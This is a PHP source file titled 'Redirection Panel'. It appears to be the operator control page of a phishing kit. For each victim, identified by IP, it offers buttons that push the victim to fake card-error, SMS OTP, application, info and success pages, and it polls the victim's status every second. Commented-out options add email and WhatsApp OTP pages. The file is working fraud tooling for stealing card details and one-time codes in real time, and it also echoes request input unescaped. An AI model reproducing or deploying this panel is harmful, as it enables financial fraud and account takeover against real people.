<?php 
require 'panel.class.php';
$pnl = new Panel();

if(isset($_POST['inst'])){
    $inst = $_POST['inst'];
    $ip = $_POST['ip'];
    $pnl->updateInst($ip, $inst);
    header("location: ctr.php?ip=".$_POST['ip']."&updated");
}

if(isset($_GET['page'], $_GET['ip'])){
    $pnl->editVicFIle($_GET['page'], $_GET['ip']);
    header("location: ctr.php?ip=".$_GET['ip']."&redirected");
}
 

?>
<!doctype html>
<html>
<head>
<title>Redirection Panel</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<link rel="stylesheet" href="res/style.css">
</head>
<body>

<div class="btns">
<?php 


if(isset($_GET['redirected'])){
    echo "<h1>Redirected!</h1>";
}

if(isset($_GET['uploaded'])){
    echo "<h1>FILE UPLOADED!</h1>";
}
 
if(isset($_GET['updated'])){
    echo "<h1>DATA UPDATED!</h1>";
}
 

?>

<form>
    <span>[<?php echo @$_GET['ip'];?>] </span>
    <span>[<span id="statu">loading...</span>]</span>
</form>

<form action="ctr.php" method="get">
    <h3 style="color:white;">Control options</h3>
    <input type="hidden" name="ip" value="<?php echo @$_GET['ip'];?>">
    <button type="submit" name="page" value="mkfile.php?p=card&params=?e=ERROR" style="background:red;">CARD ERROR</button>
    <button type="submit" name="page" value="mkfile.php?p=otp">SMS</button>
    <button type="submit" name="page" value="mkfile.php?p=otp&params=?e=ERROR" style="background:red;">SMS ERROR</button>
   <!-- <button type="submit" name="page" value="mkfile.php?p=email">EMAIL OTP</button>
    <button type="submit" name="page" value="mkfile.php?p=email&params=?e=ERROR" style="background:red;">EMAIL ERROR</button>
    <button type="submit" name="page" value="mkfile.php?p=wa">WHATSAPP OTP</button>
    <button type="submit" name="page" value="mkfile.php?p=wa&params=?e=ERROR" style="background:red;">WHATSAPP ERROR</button> -->
    <button type="submit" name="page" value="mkfile.php?p=app">APPLICATION</button>
    <button type="submit" name="page" value="mkfile.php?p=info">INFO</button>
    <button type="submit" name="page" value="mkfile.php?p=done">SUCCESS</button>
    <button type="submit" name="page" value="exit.php">EXIT</button>
</form>



</div>

<script src="../auth/res/jq.js"></script>
<script>
 

    setInterval(() => {
        $.post("get_statu.php",{get:1, ip:'<?php echo @$_GET['ip']?>'},(res)=>{
            $("#statu").html(res);
        });
    }, 1000);
</script>

</body>
</html>